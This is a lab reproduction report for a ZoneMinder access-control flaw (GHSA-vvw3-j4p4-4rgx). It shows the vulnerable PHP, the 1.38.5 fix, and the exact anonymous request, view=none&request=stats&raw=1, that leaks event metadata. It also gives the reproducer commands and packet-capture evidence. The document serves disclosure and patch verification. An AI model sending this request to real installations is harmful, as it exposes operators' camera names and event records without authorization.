# GHSA-vvw3-j4p4-4rgx / ZoneMinder — unauthenticated event metadata via `view=none`

Lab: `zoneminder-1.38/` (this directory). Builds: ZoneMinder **1.38.1** (vulnerable)
and **1.38.5** (fixed). Debian bookworm, x86_64 host, Docker.

**No CVE was assigned for this issue.** The GHSA identifier is the only one that
exists, so it is what this report and its reproducer are named after. Nothing is
renumbered to make it look like a CVE.

---

## 1. Summary

`web/index.php` exempts `view=none` from the mandatory-authentication branch. That
same branch is what answers **401** for AJAX requests, so exempting `view=none` also
exempts every `view=none&request=…` — including `request=stats`, whose `raw` branch
in `web/ajax/stats.php` has no `canView()` check of its own.

An anonymous client therefore receives complete `Events` rows joined with
`Monitors`, including `Name`, `Cause`, `Notes`, `StartDateTime` and `MonitorName`.

Impact is read-only disclosure of recorded-event metadata: camera names, event
descriptions and timestamps. It is not code execution and not a memory-safety bug.
CWE-284 (improper access control) / CWE-862 (missing authorization).

## 2. Affected product and version

| | |
|---|---|
| Product | ZoneMinder |
| Affected | 1.38.1 |
| Fixed | 1.38.5 (the advisory names 1.38.5 for this one, and 1.38.5 is what was run) |
| GHSA | GHSA-vvw3-j4p4-4rgx |
| CVE | **none assigned** |

## 3. Vulnerable code fragment

`web/index.php`, 1.38.1 line 246:

```php
if ( ZM_OPT_USE_AUTH and (!isset($user)) and ($view != 'login') and ($view != 'none') ) {
  if ($request) {
    # requests only return json
    header('HTTP/1.1 401 Unauthorized');
    exit;
  }
  ...
}
```

`view=none` short-circuits the whole branch, 401-for-AJAX included.

`web/ajax/stats.php`, 1.38.1 — the first lines of the file, with no guard:

```php
<?php
if (empty($_REQUEST['eid'])) ajaxError('Event Id Not Provided');
if (empty($_REQUEST['fid'])) ajaxError('Frame Id Not Provided');
```

The `raw` branch below returns the row set directly. Its sibling
`getStatsTableHTML()` does check `canView()`; `raw` does not.

1.38.5 adds one line to `stats.php`:

```php
<?php
if (!canView('Events')) ajaxError('Insufficient permissions');
```

and tightens the gate in `index.php` so `request` cannot ride on `view=none`:

```php
if ( ZM_OPT_USE_AUTH and (!isset($user) or !($user instanceof ZM\User))
     and ($request or (($view != 'login') and ($view != 'none'))) )
```

Measured, the tightened gate is what stops this request: on 1.38.5 the anonymous
`view=none&request=stats&raw=1` is answered **401** before `stats.php` is reached.
That means the `canView()` line in `stats.php` did not have to fire for this
request — both would stop it, and this lab cannot say which one a given deployment
relies on.

## 4. Attack path

1. `GET /zm/index.php?view=none&request=stats&eid=1&fid=1&raw=1`.
2. No cookie, no credentials.
3. `view=none` exempts the request from the auth gate, so the 401-for-AJAX branch
   never runs.
4. `web/ajax/stats.php` `raw` returns the joined row set.

## 5. What is returned

Measured response on 1.38.1 (1018 bytes), abridged:

```json
{"result":"Ok","raw":[{"Id":1,"MonitorId":1,"EventId":1,"FrameId":1,
  "Score":50,"Name":"Lab Event","Cause":"Continuous",
  "StartDateTime":"2026-11-30 03:00:00","Notes":"seed event for the …lab",
  "MonitorName":"Lab Camera", …}]}
```

`eid` and `fid` are required and must match a `Stats` row. The lab image seeds
`eid=1, fid=1`, which is why the reproducer defaults to those values.

**An empty `raw: []` is not "not vulnerable".** It means the request reached the
unguarded sink but no `Stats` row matched the ids. The reproducer distinguishes that
from a rejection and prints a note rather than a pass or a plain failure — the two
outcomes would otherwise be indistinguishable to anyone reading a FAIL line.

## 6. Reproduction

```bash
python3 poc/GHSA-vvw3-j4p4-4rgx.py --expect 1.38.1 --image yixuan/zoneminder:1.38.1
python3 poc/GHSA-vvw3-j4p4-4rgx.py --expect 1.38.5 --image yixuan/zoneminder:1.38.5
python3 poc/GHSA-vvw3-j4p4-4rgx.py --expect 1.38.1 --target http://127.0.0.1:8099 --eid 1 --fid 1
```

Measured, one run each:

```
1.38.1
  control   view=console (no session)          challenged (302)   challenged   OK
  exploit   view=none&request=stats&raw=1      row disclosed (1018B)  row disclosed  OK
HEADLINE : CONFIRMED -- an anonymous client received a full Events row, including
           the seeded marker, from view=none&request=stats&raw=1

1.38.5
  control   view=console (no session)          challenged (302)   challenged   OK
  exploit   view=none&request=stats&raw=1      challenged (401)   challenged   OK
HEADLINE : CONFIRMED -- view=none no longer bypasses the AJAX auth branch: the same
           anonymous request is challenged
```

The assertion is on the **content**: the harness seeded the string `seed event` into
the event, and the exploit row only passes when that string comes back to an
anonymous client. "HTTP 200 with some JSON" would not distinguish this from a
legitimately public endpoint.

The control row is what makes the result attributable. If `view=console` were itself
open to anonymous clients, a row returned by the stats request would not be a
finding at all — the application would simply be public. The script aborts when the
control is not challenged rather than reporting a pass.

## 7. Evidence

`captures/GHSA-vvw3-j4p4-4rgx.pcap` — one full run against 1.38.1, host `dumpcap`,
20 packets.

```
tshark -r captures/GHSA-vvw3-j4p4-4rgx.pcap -Y 'http.request' \
       -T fields -e frame.number -e http.request.uri
4    /zm/index.php?view=console                              <- control, 302
14   /zm/index.php?view=none&request=stats&eid=1&fid=1&raw=1 <- exploit, 200
```

The 200 response body in the capture carries the full row, `Name":"Lab Event"`,
`MonitorName":"Lab Camera"` and the seeded `Notes` string — so the capture is
evidence for the disclosure itself, not merely for a request being sent.

## 8. Fidelity and gaps

Genuine vendor code: the `web/` tree of the vendor package on both builds,
unmodified.

### What the differential does and does not show

It shows the anonymous request being answered with a full row on 1.38.1 and refused
on 1.38.5. It does **not** isolate which of the two 1.38.5 changes does the work for
this request — the gate fires first, so the `canView()` line in `stats.php` is not
what this measured request hits. A deployment that only carried the `stats.php` line
would presumably also be protected, but that build was not made and this report does
not claim it.

### Not covered

- **Which fields a real installation exposes.** This lab seeds one event with benign
  content. What an operator names their cameras is what leaks.
- **Other `view=none&request=…` combinations.** `request=stats` was the one the
  advisory names. The gate that exempts `view=none` exempts all of them, so there may
  be others; enumerating them was not done.
- **Write or state-changing `view=none` requests.** Only the read path was tested.
  Whether a POST under `view=none` reaches anything that writes was not attempted,
  and the report makes no claim either way.
- **The non-raw path.** `getStatsTableHTML()` has its own `canView()` and was not
  separately exercised.

## 9. Remediation

Upgrade to 1.38.5. The structural fix is in the gate: `view=none` exists so the
page shell can render, and it should never have exempted requests. Any deployment
that cannot upgrade should block `view=none` combined with a `request` parameter at
the reverse proxy — a narrow rule, and one that is easy to get wrong, which is why
the vendor fix is preferred.
